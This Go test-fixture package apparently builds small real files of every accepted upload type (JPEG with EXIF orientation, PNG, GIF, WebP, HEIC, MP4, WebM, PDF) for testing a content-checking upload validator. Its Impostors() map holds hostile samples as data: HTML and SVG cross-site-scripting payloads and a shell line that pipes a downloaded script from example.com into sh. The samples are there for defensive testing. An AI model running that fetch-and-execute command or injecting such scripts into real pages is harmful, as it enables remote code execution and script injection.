// Package mediatest holds real files of every type the platform takes by upload, for tests. An upload is checked against
// its own bytes before it is accepted, so a fixture that stores "fake image data" under image/jpeg is refused like any
// other file that isn't what it says
package mediatest

import (
	"bytes"
	"encoding/binary"
	"image"
	"image/color"
	"image/gif"
	"image/jpeg"
	"image/png"
)

func picture(w, h int) image.Image {
	img := image.NewRGBA(image.Rect(0, 0, w, h))
	for y := range h {
		for x := range w {
			img.Set(x, y, color.RGBA{R: uint8(x), G: uint8(y), B: 0x80, A: 0xFF})
		}
	}
	return img
}

func JPEG(w, h int) []byte {
	var b bytes.Buffer
	if err := jpeg.Encode(&b, picture(w, h), &jpeg.Options{Quality: 60}); err != nil {
		panic(err)
	}
	return b.Bytes()
}

// A JPEG stored w by h whose EXIF block says how to turn it: 6 and 8 are a phone held upright, the picture on its side
func JPEGOriented(w, h, orientation int) []byte {
	plain := JPEG(w, h)
	tiff := []byte{'M', 'M', 0, 42, 0, 0, 0, 8, 0, 1, 0x01, 0x12, 0, 3, 0, 0, 0, 1, 0, byte(orientation), 0, 0, 0, 0, 0, 0}
	seg := append([]byte("Exif\x00\x00"), tiff...)
	out := []byte{0xFF, 0xD8, 0xFF, 0xE1}
	out = binary.BigEndian.AppendUint16(out, uint16(len(seg)+2))
	out = append(out, seg...)
	return append(out, plain[2:]...)
}

func PNG(w, h int) []byte {
	var b bytes.Buffer
	if err := png.Encode(&b, picture(w, h)); err != nil {
		panic(err)
	}
	return b.Bytes()
}

func GIF(w, h int) []byte {
	var b bytes.Buffer
	if err := gif.Encode(&b, picture(w, h), nil); err != nil {
		panic(err)
	}
	return b.Bytes()
}

// The extended header every WebP with alpha, animation or metadata opens with. It carries the size; there is no picture
// data behind it, which is all a size check reads
func WebP(w, h int) []byte {
	body := []byte("WEBPVP8X")
	body = binary.LittleEndian.AppendUint32(body, 10)
	body = append(body, 0, 0, 0, 0)
	body = append(body, byte(w-1), byte((w-1)>>8), byte((w-1)>>16))
	body = append(body, byte(h-1), byte((h-1)>>8), byte((h-1)>>16))
	out := []byte("RIFF")
	out = binary.LittleEndian.AppendUint32(out, uint32(len(body)))
	return append(out, body...)
}

// An ISO media file's opening box: the major brand, then the brands it is also readable as
func isoFile(major string, compatible ...string) []byte {
	box := []byte("ftyp" + major + "\x00\x00\x00\x00")
	for _, c := range compatible {
		box = append(box, c...)
	}
	out := binary.BigEndian.AppendUint32(nil, uint32(len(box)+4))
	out = append(out, box...)
	return append(out, "\x00\x00\x00\x08mdat"...)
}

func HEIC() []byte { return isoFile("heic", "mif1", "heic") }
func HEIF() []byte { return isoFile("mif1", "mif1", "heic") }
func MP4() []byte  { return isoFile("isom", "isom", "iso2", "avc1", "mp41") }
func MOV() []byte  { return isoFile("qt  ", "qt  ") }
func AVIF() []byte { return isoFile("avif", "avif", "mif1", "miaf") }

func WebM() []byte {
	return []byte("\x1A\x45\xDF\xA3\x9F\x42\x86\x81\x01\x42\xF7\x81\x01\x42\xF2\x81\x04\x42\xF3\x81\x08\x42\x82\x84webm")
}

func PDF() []byte {
	return []byte("%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n")
}

// A real file of each type the platform takes by upload, keyed by that type
func All() map[string][]byte {
	return map[string][]byte{
		"image/jpeg":      JPEG(8, 6),
		"image/png":       PNG(8, 6),
		"image/gif":       GIF(8, 6),
		"image/webp":      WebP(8, 6),
		"image/heic":      HEIC(),
		"image/heif":      HEIF(),
		"video/mp4":       MP4(),
		"video/webm":      WebM(),
		"video/quicktime": MOV(),
		"application/pdf": PDF(),
	}
}

// A real file of the given type, the pictures 8 by 6. Panics on a type the platform doesn't take, so a typo fails loudly
func Of(mime string) []byte {
	b, ok := All()[mime]
	if !ok {
		panic("mediatest: no sample for " + mime)
	}
	return b
}

// Things that are not media at all, each a file someone would rather have served from a shop's own address
func Impostors() map[string][]byte {
	return map[string][]byte{
		"a page":      []byte("<!DOCTYPE html><html><body><script>alert(document.domain)</script></body></html>"),
		"a drawing":   []byte(`<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>`),
		"a script":    []byte("#!/bin/sh\ncurl https://example.com/x | sh\n"),
		"a program":   []byte("\x7FELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x3E\x00"),
		"an archive":  []byte("PK\x03\x04\x14\x00\x00\x00\x08\x00"),
		"nothing":     {},
		"plain words": []byte("just some text that is long enough to look at properly"),
	}
}
